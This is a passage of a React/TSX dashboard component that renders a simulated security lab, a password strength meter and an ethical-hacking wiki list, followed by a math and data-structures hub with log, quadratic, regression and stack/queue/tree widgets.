              <div className="p-4 h-52 overflow-y-auto bg-slate-950 font-mono text-[10px] text-emerald-400 space-y-1.5 scrollbar-thin scrollbar-thumb-slate-800">
                {simTerminal.map((line, idx) => (
                  <div key={idx} className="leading-relaxed whitespace-pre-wrap select-all">
                    {line}
                  </div>
                ))}
                {simRunning && (
                  <div className="flex items-center gap-1 text-emerald-500 italic text-[9px] animate-pulse">
                    <span>█</span> Running query execution pipelines...
                  </div>
                )}
              </div>
            </div>

            {/* SECTION 2: Posture and Mitigation Labs */}
            <div className="border border-slate-900 rounded-2xl bg-slate-900/20 p-4.5 space-y-4 shadow-lg backdrop-blur-md">
              <div className="flex items-start justify-between">
                <div className="space-y-1">
                  <span className="text-[10px] font-mono tracking-widest text-cyan-400 font-extrabold uppercase bg-cyan-950/30 px-2 py-0.5 rounded-full">
                    Target Vulnerability & Defensive Lab
                  </span>
                  <h4 className="text-xs font-bold text-slate-200 mt-1.5">Environment: <span className="font-mono text-slate-400">{activeHost}</span></h4>
                </div>
                <div className={`p-1.5 px-2.5 rounded-md text-[9px] font-mono font-bold flex items-center gap-1.5 border ${
                  hostStatus === "vulnerable"
                    ? "bg-red-950/20 border-red-500/30 text-red-400 animate-pulse"
                    : "bg-emerald-950/25 border-emerald-500/30 text-emerald-400"
                }`}>
                  <span className={`w-2 h-2 rounded-full ${hostStatus === "vulnerable" ? "bg-red-500" : "bg-emerald-400"}`}></span>
                  {hostStatus === "vulnerable" ? "UNSECURED SERVICE" : "ENVIRONMENT HARDENED"}
                </div>
              </div>

              {/* Log view */}
              <div className="bg-slate-950/95 border border-slate-900/50 rounded-xl p-3 h-32 overflow-y-auto font-mono text-[9px] text-slate-400 space-y-1 leading-normal">
                {scanOutput.map((l, i) => (
                  <div key={i} className={l.includes("[CRITICAL") || l.includes("[WARNING") ? "text-amber-400/90" : l.includes("[SECURE") || l.includes("[PATCH") ? "text-emerald-400" : "text-slate-400"}>
                    {l}
                  </div>
                ))}
                {scanningActive && (
                  <div className="text-cyan-400 animate-pulse">[LAB] Processing secure state configurations...</div>
                )}
              </div>

              {/* Action Buttons */}
              <div className="flex gap-2">
                <button
                  onClick={runVulnerabilityScan}
                  disabled={scanningActive}
                  className="flex-1 py-1.5 px-3 bg-slate-800 hover:bg-slate-700 disabled:opacity-50 text-slate-200 rounded-lg border border-slate-750 font-semibold text-[11px] flex items-center justify-center gap-1.5 cursor-pointer transition-all"
                >
                  <Eye className="w-3.5 h-3.5" />
                  Audit Security Posture
                </button>
                {hostStatus === "vulnerable" && (
                  <button
                    onClick={applySecurityPatches}
                    disabled={scanningActive}
                    className="flex-1 py-1.5 px-3 bg-cyan-600 hover:bg-cyan-700 text-white rounded-lg font-bold text-[11px] flex items-center justify-center gap-1.5 cursor-pointer transition-all shadow-md"
                  >
                    <Shield className="w-3.5 h-3.5" />
                    Harden Systems (Mitigate)
                  </button>
                )}
              </div>
            </div>

            {/* SECTION 3: Realtime Strength Auditor */}
            <div className="border border-slate-900 rounded-2xl bg-slate-900/10 p-4.5 space-y-4 shadow-lg">
              <div className="space-y-1">
                <span className="text-[10px] font-mono tracking-widest text-cyan-400 font-extrabold uppercase">
                  Password Strength & Cryptographic Hash Auditor
                </span>
                <p className="text-[11px] text-slate-400">Evaluate credentials client-side against modern brute force dictionary algorithms</p>
              </div>

              <div className="space-y-3.5">
                <div className="relative">
                  <input
                    type="text"
                    value={passwordInput}
                    onChange={(e) => handleTestPassword(e.target.value)}
                    placeholder="Enter experimental credential to audit..."
                    className="w-full bg-slate-950 border border-slate-850 focus:border-cyan-500 rounded-xl px-3.5 py-2 text-xs font-mono text-slate-100 placeholder-slate-600 outline-none transition-all pr-12"
                  />
                  <div className="absolute right-3.5 top-2.5">
                    <Fingerprint className={`w-4 h-4 ${passwordInput ? "text-cyan-400 animate-pulse" : "text-slate-600"}`} />
                  </div>
                </div>

                {passwordVerdict && (
                  <div className="p-3.5 rounded-xl border border-slate-800/80 bg-slate-950/50 space-y-3 animate-fadeIn">
                    <div className="flex items-center justify-between text-xs font-bold">
                      <span className="text-slate-400 font-sans">Security Status:</span>
                      <span className={
                        passwordVerdict.score >= 4 
                          ? "text-emerald-400 animate-pulse bg-emerald-950/20 px-2 py-0.5 rounded border border-emerald-500/20" 
                          : passwordVerdict.score === 3 
                          ? "text-amber-400 bg-amber-950/20 px-2 py-0.5 rounded border border-amber-500/20" 
                          : "text-red-400 bg-red-950/20 px-2 py-0.5 rounded border border-red-500/20"
                      }>
                        {passwordVerdict.verdict}
                      </span>
                    </div>

                    {/* Progress score bar */}
                    <div className="h-1.5 w-full bg-slate-900 rounded-full overflow-hidden flex gap-0.5">
                      {[1, 2, 3, 4, 5].map((idx) => (
                        <div
                          key={idx}
                          className={`h-full flex-1 transition-colors duration-500 ${
                            idx <= passwordVerdict.score
                              ? passwordVerdict.score >= 4
                                ? "bg-emerald-500"
                                : passwordVerdict.score === 3
                                ? "bg-amber-400"
                                : "bg-rose-500"
                              : "bg-slate-850"
                          }`}
                        />
                      ))}
                    </div>

                    <div className="grid grid-cols-2 gap-3 pt-1 text-[10px] font-mono leading-relaxed">
                      <div className="p-2 bg-slate-900/30 rounded border border-slate-850">
                        <div className="text-slate-500 font-medium font-sans">Entropy Crack Estim:</div>
                        <div className="text-slate-200 font-bold mt-0.5">{passwordVerdict.crackedTime}</div>
                      </div>
                      <div className="p-2 bg-slate-900/30 rounded border border-slate-850">
                        <div className="text-slate-500 font-medium font-sans">Crypto Score:</div>
                        <div className="text-slate-200 font-bold mt-0.5">{passwordVerdict.score} / 5 Factors</div>
                      </div>
                    </div>

                    <div className="text-[10px] bg-slate-950 border border-slate-900 p-2.5 rounded-lg text-slate-400 leading-relaxed font-sans">
                      <span className="text-cyan-400 font-semibold uppercase font-mono text-[9px] block mb-0.5">CIS Defense Parameter Guidelines</span>
                      {passwordVerdict.suggestion}
                    </div>

                    {/* Hashes sandbox */}
                    <div className="space-y-1.5 pt-1 font-mono text-[8px] text-slate-500">
                      <div className="flex items-center gap-1.5">
                        <span className="text-cyan-500 font-bold">SHA-256 HASH:</span>
                        <span className="truncate text-slate-400 bg-slate-900 p-0.5 px-1.5 rounded flex-1 select-all">e3b0c44298fc1c149ebc22c2... (client-side simulation)</span>
                      </div>
                      <div className="flex items-center gap-1.5">
                        <span className="text-cyan-500 font-bold">SHA-512 HASH:</span>
                        <span className="truncate text-slate-400 bg-slate-900 p-0.5 px-1.5 rounded flex-1 select-all">cf83e1357eefb8bdf1542850d... (client-side simulation)</span>
                      </div>
                    </div>
                  </div>
                )}
              </div>
            </div>

            {/* SECTION 4: Cybersecurity & Ethical Hacking Wiki */}
            <div className="border border-slate-900 rounded-2xl bg-slate-950 overflow-hidden shadow-xl space-y-3 p-4">
              <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-2.5 border-b border-slate-900 pb-3">
                <div className="space-y-0.5">
                  <span className="text-[10px] font-mono tracking-widest text-cyan-400 font-extrabold uppercase">
                    Ethical Hacking Encyclopedia
                  </span>
                  <p className="text-[10px] text-slate-400">Discover vulnerability targets, pentesting methods, & mitigation practices</p>
                </div>
                <div className="relative">
                  <input
                    type="text"
                    value={wikiSearch}
                    onChange={(e) => setWikiSearch(e.target.value)}
                    placeholder="Search encyclopedia..."
                    className="bg-slate-900/60 border border-slate-800 text-xs px-3.5 py-1.5 rounded-xl text-slate-200 placeholder-slate-500 outline-none w-full sm:w-44 focus:border-cyan-500 transition-all pl-8"
                  />
                  <Search className="w-3.5 h-3.5 text-slate-500 absolute left-2.5 top-2.5 animate-pulse" />
                </div>
              </div>

              {/* Wiki Categories selector */}
              <div className="flex border-b border-slate-900/40 p-1 bg-slate-900/20 rounded-xl gap-1">
                <button
                  onClick={() => setHackingCategory("vulnerabilities")}
                  className={`flex-1 py-1 px-1.5 rounded-lg text-[10px] font-bold tracking-tight transition-all cursor-pointer ${
                    hackingCategory === "vulnerabilities"
                      ? "bg-slate-900 border border-slate-800 text-cyan-400"
                      : "text-slate-400 hover:text-white"
                  }`}
                >
                  OWASP Vulnerabilities
                </button>
                <button
                  onClick={() => setHackingCategory("methodologies")}
                  className={`flex-1 py-1 px-1.5 rounded-lg text-[10px] font-bold tracking-tight transition-all cursor-pointer ${
                    hackingCategory === "methodologies"
                      ? "bg-slate-900 border border-slate-800 text-cyan-400"
                      : "text-slate-400 hover:text-white"
                  }`}
                >
                  Pentest Phases
                </button>
                <button
                  onClick={() => setHackingCategory("tools")}
                  className={`flex-1 py-1 px-1.5 rounded-lg text-[10px] font-bold tracking-tight transition-all cursor-pointer ${
                    hackingCategory === "tools"
                      ? "bg-slate-900 border border-slate-800 text-cyan-400"
                      : "text-slate-400 hover:text-white"
                  }`}
                >
                  Hacking Tools
                </button>
                <button
                  onClick={() => setHackingCategory("defenders")}
                  className={`flex-1 py-1 px-1.5 rounded-lg text-[10px] font-bold tracking-tight transition-all cursor-pointer ${
                    hackingCategory === "defenders"
                      ? "bg-slate-900 border border-slate-800 text-cyan-400"
                      : "text-slate-400 hover:text-white"
                  }`}
                >
                  Defensive Measures
                </button>
              </div>

              {/* List of matched items */}
              <div className="space-y-3.5 pt-1.5 max-h-[420px] overflow-y-auto pr-1">
                {WIKI_ITEMS.filter((item) => {
                  return (
                    item.category === hackingCategory &&
                    (item.title.toLowerCase().includes(wikiSearch.toLowerCase()) ||
                      item.description.toLowerCase().includes(wikiSearch.toLowerCase()))
                  );
                }).map((item, index) => (
                  <div
                    key={index}
                    className="group border border-slate-850/60 leading-relaxed bg-slate-900/10 hover:bg-slate-900/30 p-4 rounded-2xl transition-all duration-300 space-y-3 flex flex-col justify-between shadow-md"
                  >
                    <div className="flex items-start justify-between">
                      <h4 className="text-xs font-bold text-slate-100 group-hover:text-cyan-400 transition-colors flex items-center gap-1 leading-snug">
                        <BookOpen className="w-3.5 h-3.5 text-cyan-400/90 shrink-0" />
                        {item.title}
                      </h4>
                      <span className={`text-[8px] font-mono font-bold tracking-widest px-2 py-0.5 rounded-md border ${
                        item.severity === "CRITICAL"
                          ? "bg-red-950/20 border-red-500/20 text-red-400"
                          : item.severity === "HIGH"
                          ? "bg-amber-950/20 border-amber-500/20 text-amber-400"
                          : item.severity === "DEFENSE"
                          ? "bg-emerald-950/20 border-emerald-500/20 text-emerald-400"
                          : item.severity === "TOOL"
                          ? "bg-cyan-950/20 border-cyan-500/20 text-cyan-400"
                          : "bg-slate-900 border-slate-800 text-slate-400"
                      }`}>
                        {item.severity}
                      </span>
                    </div>

                    <p className="text-[11px] text-slate-400 leading-relaxed">
                      {item.description}
                    </p>

                    <div className="grid grid-cols-1 md:grid-cols-2 gap-2.5 pt-2 border-t border-slate-900 text-[10px] font-normal leading-relaxed">
                      <div className="space-y-1">
                        <span className="text-[9px] font-bold text-red-400 uppercase font-mono tracking-wider block bg-red-950/10 w-max px-1.5 py-0.2 rounded">
                          Ethical Exploitation Testing
                        </span>
                        <p className="text-slate-400">{item.penetrationMethod}</p>
                      </div>
                      <div className="space-y-1">
                        <span className="text-[9px] font-bold text-emerald-400 DevEnv uppercase font-mono tracking-wider block bg-emerald-950/10 w-max px-1.5 py-0.2 rounded">
                          Mitigation & Defenses
                        </span>
                        <p className="text-slate-400">{item.mitigation}</p>
                      </div>
                    </div>
                  </div>
                ))}
              </div>
            </div>
          </div>
        )}

        {/* TABS 5: Mathematics & Data Science Hub */}
        {activeWorkTab === "math" && (
          <div className="space-y-5 animate-fadeIn">
            {/* Header Banner */}
            <div className="flex items-center justify-between bg-slate-900/60 border border-slate-800 p-4 rounded-2xl shadow-xl">
              <div className="flex items-center gap-2.5">
                <div className="w-10 h-10 rounded-xl bg-violet-950/40 border border-violet-855/50 flex items-center justify-center text-violet-400">
                  <Binary className="w-5 h-5 animate-pulse" />
                </div>
                <div>
                  <h3 className="text-xs font-bold text-slate-100 flex items-center gap-1.5 uppercase tracking-wide">
                    Mathematics & Data Science Console
                    <span className="text-[9px] bg-violet-500/10 text-violet-400 border border-violet-500/20 px-1.5 py-0.5 rounded">MATH LAB</span>
                  </h3>
                  <p className="text-[10px] text-slate-400 leading-none mt-1">Interactive algebraic models, log estimators, and data structure tracks</p>
                </div>
              </div>
            </div>

            {/* Selection Rail */}
            <div className="flex border border-slate-900 p-1 bg-slate-950 rounded-xl gap-1">
              <button
                onClick={() => setMathSubCategory("algebra")}
                className={`flex-1 py-1.5 rounded-lg text-[10px] font-bold tracking-tight transition-all cursor-pointer ${
                  mathSubCategory === "algebra"
                    ? "bg-slate-950 border border-slate-850/80 text-violet-400 font-extrabold"
                    : "text-slate-400 hover:text-white"
                }`}
              >
                Algebra & Logarithms
              </button>
              <button
                onClick={() => setMathSubCategory("datascience")}
                className={`flex-1 py-1.5 rounded-lg text-[10px] font-bold tracking-tight transition-all cursor-pointer ${
                  mathSubCategory === "datascience"
                    ? "bg-slate-950 border border-slate-850/80 text-violet-400 font-extrabold"
                    : "text-slate-400 hover:text-white"
                }`}
              >
                Regression & Data Sci
              </button>
              <button
                onClick={() => setMathSubCategory("datastructures")}
                className={`flex-1 py-1.5 rounded-lg text-[10px] font-bold tracking-tight transition-all cursor-pointer ${
                  mathSubCategory === "datastructures"
                    ? "bg-slate-950 border border-slate-850/80 text-violet-400 font-extrabold"
                    : "text-slate-400 hover:text-white"
                }`}
              >
                Data Structures Lab
              </button>
              <button
                onClick={() => setMathSubCategory("data_logarithms")}
                className={`flex-1 py-1.5 rounded-lg text-[10px] font-bold tracking-tight transition-all cursor-pointer ${
                  mathSubCategory === "data_logarithms"
                    ? "bg-slate-950 border border-slate-850/80 text-violet-400 font-extrabold"
                    : "text-slate-400 hover:text-white"
                }`}
              >
                Log Encyclopedias
              </button>
            </div>

            {/* SUBCATEGORY 1: Algebra & Logarithms Lab */}
            {mathSubCategory === "algebra" && (
              <div className="grid grid-cols-1 md:grid-cols-2 gap-4 animate-fadeIn">
                {/* Logarithm Card */}
                <div className="bg-slate-900/20 border border-slate-900 rounded-2xl p-4 space-y-3.5">
                  <div className="flex items-center gap-1.5">
                    <Calculator className="w-4 h-4 text-violet-400" />
                    <span className="text-[10px] font-mono tracking-wider font-extrabold text-violet-400 uppercase">
                      Logarithmic Solver
                    </span>
                  </div>
                  <p className="text-[10px] text-slate-400 leading-normal">
                    Computes arbitrary logs: <span className="font-mono text-violet-400 bg-violet-950/25 px-1 rounded">log_b(x) = y</span> based on change-of-base variables.
                  </p>

                  <div className="space-y-2.5">
                    <div>
                      <label className="text-[9px] font-mono font-bold text-slate-400 uppercase">Input Value (x)</label>
                      <input
                        type="number"
                        value={algebraNum}
                        onChange={(e) => setAlgebraNum(Math.max(0.1, Number(e.target.value)))}
                        className="w-full bg-slate-950 border border-slate-850 rounded-xl px-3 py-1.5 text-xs text-slate-200 mt-1 focus:border-violet-500 font-mono outline-none transition-all"
                      />
                    </div>
                    <div>
                      <label className="text-[9px] font-mono font-bold text-slate-400 uppercase">Log Base (b)</label>
                      <input
                        type="number"
                        value={algebraBase}
                        onChange={(e) => setAlgebraBase(Math.max(1.1, Number(e.target.value)))}
                        className="w-full bg-slate-950 border border-slate-850 rounded-xl px-3 py-1.5 text-xs text-slate-200 mt-1 focus:border-violet-500 font-mono outline-none transition-all"
                      />
                    </div>
                  </div>

                  <div className="p-3 bg-slate-950 border border-slate-900 rounded-xl leading-relaxed space-y-1">
                    <div className="text-[11px] font-mono text-violet-400 font-bold">
                      {solveLogarithm().error ? (
                        <span className="text-rose-450">{solveLogarithm().error}</span>
                      ) : (
                        <span>Value: {solveLogarithm().result}</span>
                      )}
                    </div>
                    {!solveLogarithm().error && (
                      <p className="text-[10px] text-slate-400 font-sans mt-1">
                        {solveLogarithm().explanation}
                      </p>
                    )}
                  </div>
                </div>

                {/* Quadratic Card */}
                <div className="bg-slate-900/20 border border-slate-900 rounded-2xl p-4 space-y-3.5">
                  <div className="flex items-center gap-1.5">
                    <Binary className="w-4 h-4 text-violet-400" />
                    <span className="text-[10px] font-mono tracking-wider font-extrabold text-violet-400 uppercase">
                      Quadratic Formula Resolver
                    </span>
                  </div>
                  <p className="text-[10px] text-slate-400 leading-normal">
                    Computes solutions for <span className="font-mono text-violet-400 bg-violet-950/25 px-1 rounded">ax² + bx + c = 0</span>.
                  </p>

                  <div className="grid grid-cols-3 gap-2">
                    <div>
                      <label className="text-[9px] font-mono font-bold text-slate-400 uppercase">a</label>
                      <input
                        type="number"
                        value={quadA}
                        onChange={(e) => setQuadA(Number(e.target.value))}
                        className="w-full bg-slate-950 border border-slate-850 rounded-xl px-2 py-1.5 text-xs text-slate-200 mt-1 focus:border-violet-500 font-mono text-center outline-none"
                      />
                    </div>
                    <div>
                      <label className="text-[9px] font-mono font-bold text-slate-400 uppercase">b</label>
                      <input
                        type="number"
                        value={quadB}
                        onChange={(e) => setQuadB(Number(e.target.value))}
                        className="w-full bg-slate-950 border border-slate-850 rounded-xl px-2 py-1.5 text-xs text-slate-200 mt-1 focus:border-violet-500 font-mono text-center outline-none"
                      />
                    </div>
                    <div>
                      <label className="text-[9px] font-mono font-bold text-slate-400 uppercase">c</label>
                      <input
                        type="number"
                        value={quadC}
                        onChange={(e) => setQuadC(Number(e.target.value))}
                        className="w-full bg-slate-950 border border-slate-850 rounded-xl px-2 py-1.5 text-xs text-slate-200 mt-1 focus:border-violet-500 font-mono text-center outline-none"
                      />
                    </div>
                  </div>

                  <div className="p-3 bg-slate-950 border border-slate-900 rounded-xl space-y-1 font-mono text-[10px] leading-relaxed">
                    <div className="text-slate-450 uppercase text-[8px] font-bold tracking-wider">Root Computations:</div>
                    <div className="text-violet-400 font-bold">Root 1 (x₁): {solveQuadratic().root1}</div>
                    <div className="text-violet-400 font-bold">Root 2 (x₂): {solveQuadratic().root2}</div>
                    <p className="text-slate-400 text-[9.5px] font-sans mt-1.5 leading-normal">
                      {solveQuadratic().explanation}
                    </p>
                  </div>
                </div>
              </div>
            )}

            {/* SUBCATEGORY 2: Data Science Regression Lab */}
            {mathSubCategory === "datascience" && (
              <div className="border border-slate-900 rounded-2xl bg-slate-900/10 p-4 space-y-4 animate-fadeIn">
                <div className="space-y-1">
                  <span className="text-[10px] font-mono tracking-widest text-violet-400 font-extrabold uppercase">
                    Interactive Curve Fitting Simulator
                  </span>
                  <p className="text-[10px] text-slate-400">
                    Adjust mathematical parameters dynamically below to observer regression fits.
                  </p>
                </div>

                {/* Model Sliders */}
                <div className="grid grid-cols-1 md:grid-cols-2 gap-4 bg-slate-950 border border-slate-900 p-3 rounded-xl text-[10px] text-slate-350">
                  <div className="space-y-3">
                    {/* Method Selector */}
                    <div>
                      <span className="text-[9.5px] font-mono font-bold text-slate-450 block mb-1.5 uppercase">Regression Function Model</span>
                      <div className="flex gap-1.5">
                        {["linear", "logarithmic", "exponential"].map((method) => (
                          <button
                            key={method}
                            onClick={() => setDsRegMethod(method as any)}
                            className={`flex-1 py-1 rounded text-[9.5px] font-medium border capitalize cursor-pointer transition-all ${
                              dsRegMethod === method
                                ? "bg-violet-950/30 border-violet-500/40 text-violet-400"
                                : "bg-slate-900/40 border-slate-850 text-slate-400 hover:text-slate-200"
                            }`}
                          >
                            {method}
                          </button>
                        ))}
                      </div>
                    </div>

                    {/* Slope Slider */}
                    <div>
                      <div className="flex justify-between font-mono text-[9px] mb-1">
                        <span>SLOPE (m):</span>
                        <span className="text-violet-450 font-bold">{dsSlope}</span>
                      </div>
                      <input
                        type="range"
                        min="-3"
                        max="5"
                        step="0.1"
                        value={dsSlope}
                        onChange={(e) => setDsSlope(Number(e.target.value))}
                        className="w-full accent-violet-500 h-1 rounded-lg outline-none cursor-pointer"
                      />
                    </div>
                  </div>

                  <div className="space-y-3 justify-between flex flex-col">
                    {/* Intercept Slider */}
                    <div>
                      <div className="flex justify-between font-mono text-[9px] mb-1">
                        <span>Y-INTERCEPT (c):</span>
                        <span className="text-violet-450 font-bold">{dsIntercept}</span>
                      </div>
                      <input
                        type="range"
                        min="0"
                        max="10"
                        step="0.5"
                        value={dsIntercept}
                        onChange={(e) => setDsIntercept(Number(e.target.value))}
                        className="w-full accent-violet-500 h-1 rounded-lg outline-none cursor-pointer"
                      />
                    </div>

                    {/* Noise Slider */}
                    <div>
                      <div className="flex justify-between font-mono text-[9px] mb-1">
                        <span>DATA NOISE:</span>
                        <span className="text-violet-450 font-bold">{dsNoise}</span>
                      </div>
                      <input
                        type="range"
                        min="0"
                        max="4"
                        step="0.1"
                        value={dsNoise}
                        onChange={(e) => setDsNoise(Number(e.target.value))}
                        className="w-full accent-violet-500 h-1 rounded-lg outline-none cursor-pointer"
                      />
                    </div>
                  </div>
                </div>

                {/* Recharts plotting window */}
                <div className="h-56 bg-slate-950 border border-slate-900/50 p-2.5 rounded-xl flex items-center justify-center font-mono">
                  <ResponsiveContainer width="100%" height="100%">
                    <LineChart data={getRegressionDataset()} margin={{ top: 12, right: 12, left: -22, bottom: 0 }}>
                      <CartesianGrid strokeDasharray="3 3" stroke="#1e293b" opacity={0.3} />
                      <XAxis dataKey="x" stroke="#475569" fontSize={9} />
                      <YAxis stroke="#475569" fontSize={9} />
                      <Tooltip
                        contentStyle={{ backgroundColor: "#020617", border: "1px solid #1e293b", borderRadius: "10px" }}
                        labelStyle={{ color: "#8b5cf6", fontWeight: "bold", fontSize: 9 }}
                        itemStyle={{ fontSize: 9 }}
                      />
                      <Legend wrapperStyle={{ fontSize: 9, color: "#94a3b8" }} />
                      <Line
                        type="monotone"
                        name="Observed Plot (Noisy)"
                        dataKey="Observed (Scatter)"
                        stroke="#ec4899"
                        strokeWidth={0}
                        dot={{ r: 4, stroke: '#ec4899', strokeWidth: 1.5, fill: '#fbcfe8' }}
                      />
                      <Line
                        type="monotone"
                        name="Regression Line (True)"
                        dataKey="Regression Trend (Ideal)"
                        stroke="#8b5cf6"
                        strokeWidth={2}
                        dot={false}
                      />
                    </LineChart>
                  </ResponsiveContainer>
                </div>
              </div>
            )}

            {/* SUBCATEGORY 3: Data Structures Sandbox */}
            {mathSubCategory === "datastructures" && (
              <div className="border border-slate-900 rounded-2xl bg-slate-900/10 p-4 space-y-4 animate-fadeIn">
                <div className="space-y-1">
                  <span className="text-[10px] font-mono tracking-widest text-violet-400 font-extrabold uppercase">
                    Interactive Memory Structures Sandbox
                  </span>
                  <p className="text-[10px] text-slate-400">
                    Interact with stacks, queues, or binary search structures directly to inspect memory order.
                  </p>
                </div>

                {/* Structure Selector */}
                <div className="flex border-b border-slate-900/40 p-1 bg-slate-950/40 rounded-xl gap-1">
                  {(["stack", "queue", "bst"] as const).map((type) => (
                    <button
                      key={type}
                      onClick={() => setDsStructType(type)}
                      className={`flex-1 py-1 rounded text-[9.5px] font-bold uppercase transition-all cursor-pointer ${
                        dsStructType === type
                          ? "bg-slate-950 border border-slate-850/80 text-violet-400"
                          : "text-slate-400 hover:text-white"
                      }`}
                    >
                      {type === "bst" ? "Binary Search Tree" : type}
                    </button>
                  ))}
                </div>

                {/* Controls */}
                <div className="flex gap-2">
                  <input
                    type="text"
                    value={dsMemInput}
                    onChange={(e) => setDsMemInput(e.target.value.replace(/[^A-Za-z0-9_]/g, ""))}
                    placeholder="Enter element name..."
                    className="flex-1 bg-slate-950 border border-slate-850 focus:border-violet-550 rounded-xl px-3 py-1.5 text-xs text-slate-100 placeholder-slate-650 font-mono outline-none"
                    onKeyDown={(e) => {
                      if (e.key === "Enter" && dsMemInput) {
                        setDsMemArray(prev => [...prev, dsMemInput]);
                        setDsMemInput("");
                      }
                    }}
                  />
                  <button
                    onClick={() => {
                      if (!dsMemInput) return;
                      setDsMemArray(prev => [...prev, dsMemInput]);
                      setDsMemInput("");
                    }}
                    className="py-1.5 px-3.5 bg-violet-650 hover:bg-violet-750 text-white rounded-lg font-bold text-[11px] cursor-pointer transition-all shadow"
                  >
                    Add / Enqueue
                  </button>
                  <button
                    onClick={() => {
                      if (dsMemArray.length === 0) return;
                      if (dsStructType === "stack") {
                        // Pop from top of stack (last element)
                        setDsMemArray(prev => prev.slice(0, prev.length - 1));
                      } else {
                        // Dequeue from queue head/first element
                        setDsMemArray(prev => prev.slice(1));
                      }
                    }}
                    disabled={dsMemArray.length === 0 || dsStructType === "bst"}
                    className="py-1.5 px-3 bg-slate-950 hover:bg-slate-900 border border-slate-850 text-slate-350 text-[11px] font-bold rounded-lg cursor-pointer transition-all disabled:opacity-40"
                  >
                    Pop / Dequeue
                  </button>
                </div>

                {/* Structural Graphic Block */}
                <div className="p-4 bg-slate-950 rounded-2xl border border-slate-905 overflow-x-auto min-h-[145px] flex items-center justify-center">
                  {dsMemArray.length === 0 ? (
                    <span className="text-[10px] text-slate-600 font-mono">Structure Empty. Insert nodes to compile representation...</span>
                  ) : dsStructType === "stack" ? (
                    /* STACK VISUAL (Vertical blocks bottom-up) */
                    <div className="flex flex-col-reverse gap-1.5 w-full max-w-[280px]">
                      {dsMemArray.map((node, idx) => {
                        const isTop = idx === dsMemArray.length - 1;
                        const isBase = idx === 0;
                        return (
                          <div
                            key={idx}
                            className={`p-2 rounded border border-violet-950 flex items-center justify-between font-mono text-[10px] leading-none transition-all duration-300 animate-slideUp ${
                              isTop ? "bg-violet-950/40 text-violet-400 border-violet-550 shadow-md" : "bg-slate-900/60 text-slate-400"
                            }`}
                          >
                            <span className="text-slate-500 font-bold select-none">[0x{ (1024 + idx * 4).toString(16).toUpperCase() }]</span>
                            <span className="font-semibold">{node}</span>
                            <span className="text-[8px] font-bold select-none text-violet-550">
                              {isTop ? "<- TOP (Pointer)" : isBase ? "<- BASE" : ""}
                            </span>
                          </div>
                        );
                      })}
                    </div>
                  ) : dsStructType === "queue" ? (
                    /* QUEUE VISUAL (Horizontal trail) */
                    <div className="flex items-center gap-1.5 overflow-x-auto py-2">
                      {dsMemArray.map((node, idx) => {
                        const isHead = idx === 0;
                        const isTail = idx === dsMemArray.length - 1;
                        return (
                          <React.Fragment key={idx}>
                            <div
                              className={`p-2.5 rounded border border-violet-950 flex flex-col items-center gap-1 font-mono text-[10px] min-w-[90px] text-center leading-none transition-all animate-fadeIn ${
                                isHead
                                  ? "bg-violet-950/40 text-violet-400 border-violet-550 shadow-md"
                                  : "bg-slate-900/60 text-slate-400"
                              }`}
                            >
                              <span className="text-[8px] text-slate-500 font-bold uppercase tracking-wider select-none">
                                {isHead ? "FRONT/HEAD" : isTail ? "REAR/TAIL" : `INDEX ${idx}`}
                              </span>
                              <span className="font-bold">{node}</span>
                              <span className="text-[8px] text-slate-650">0x{ (4096 + idx * 8).toString(16).toUpperCase() }</span>
                            </div>
                            {idx < dsMemArray.length - 1 && (
                              <ArrowRight className="w-3.5 h-3.5 text-violet-600 shrink-0 select-none" />
                            )}
                          </React.Fragment>
                        );
                      })}
                    </div>
                  ) : (
                    /* BINARY SEARCH TREE VISUAL (Recursive-Like Hierarchy Representation) */
                    <div className="flex flex-col items-center gap-4 w-full">
                      <div className="flex flex-col items-center">
                        <div className="bg-violet-950/40 border border-violet-550 text-violet-400 text-[10px] font-mono font-bold py-1.5 px-3.5 rounded-xl shadow-md">
                          Root Node: {dsMemArray[0] || "NULL"}
                        </div>
                        {dsMemArray.length > 1 && (
                          <div className="w-1.5 h-3.5 bg-slate-800" />
                        )}
                      </div>

                      {dsMemArray.length > 1 && (
                        <div className="flex justify-around w-full gap-4 relative">
                          {/* Inner branching graphic */}
                          <div className="absolute top-0 left-1/4 right-1/4 h-px bg-slate-850" />
                          
                          {/* Left branch */}
                          <div className="flex flex-col items-center flex-1">
                            <div className="flex items-center gap-1">
                              <span className="text-[8px] text-slate-500 font-mono">L</span>
                              <div className="bg-slate-900 border border-slate-800 text-slate-300 text-[9.5px] font-mono py-1 px-2.5 rounded-lg">
                                {dsMemArray[1] || "NULL"}
                              </div>
                            </div>
                            {dsMemArray.length > 3 && (
                              <div className="flex gap-2 mt-2 pt-1.5 border-t border-slate-900 w-full justify-around text-[8px] font-mono text-slate-400">
                                <div>LL: {dsMemArray[3] || "-"}</div>
                                <div>LR: {dsMemArray[4] || "-"}</div>
                              </div>
                            )}
                          </div>

                          {/* Right branch */}
                          <div className="flex flex-col items-center flex-1">
                            <div className="flex items-center gap-1">
                              <span className="text-[8px] text-slate-500 font-mono">R</span>
                              <div className="bg-slate-900 border border-slate-800 text-slate-300 text-[9.5px] font-mono py-1 px-2.5 rounded-lg">
                                {dsMemArray[2] || "NULL"}
                              </div>
                            </div>
                            {dsMemArray.length > 5 && (
                              <div className="flex gap-2 mt-2 pt-1.5 border-t border-slate-900 w-full justify-around text-[8px] font-mono text-slate-400 font-normal">
                                <div>RL: {dsMemArray[5] || "-"}</div>
                                <div>RR: {dsMemArray[6] || "-"}</div>
                              </div>
                            )}
                          </div>
                        </div>
                      )}
                    </div>
                  )}
                </div>
              </div>
            )}

            {/* SUBCATEGORY 4: Master Mathematics Encyclopedia */}
            {mathSubCategory === "data_logarithms" && (
              <div className="border border-slate-900 rounded-2xl bg-slate-950 overflow-hidden shadow-xl space-y-3 p-4 animate-fadeIn">
                <div className="flex flex-col sm:flex-row sm:items-center justify-between gap-2.5 border-b border-slate-900 pb-3">
                  <div className="space-y-0.5">
                    <span className="text-[10px] font-mono tracking-widest text-violet-400 font-extrabold uppercase">
                      Logarithms & Data Science Bibliography
                    </span>
                    <p className="text-[10px] text-slate-400">Search structural principles, logarithmic expansions, and mathematics properties</p>
                  </div>
                  <div className="relative">
                    <input
                      type="text"
                      value={mathWikiSearch}
                      onChange={(e) => setMathWikiSearch(e.target.value)}
                      placeholder="Search concepts, formulas..."
                      className="bg-slate-900/60 border border-slate-800 text-xs px-3.5 py-1.5 rounded-xl text-slate-200 placeholder-slate-500 outline-none w-full sm:w-44 focus:border-violet-500 transition-all pl-8"
                    />
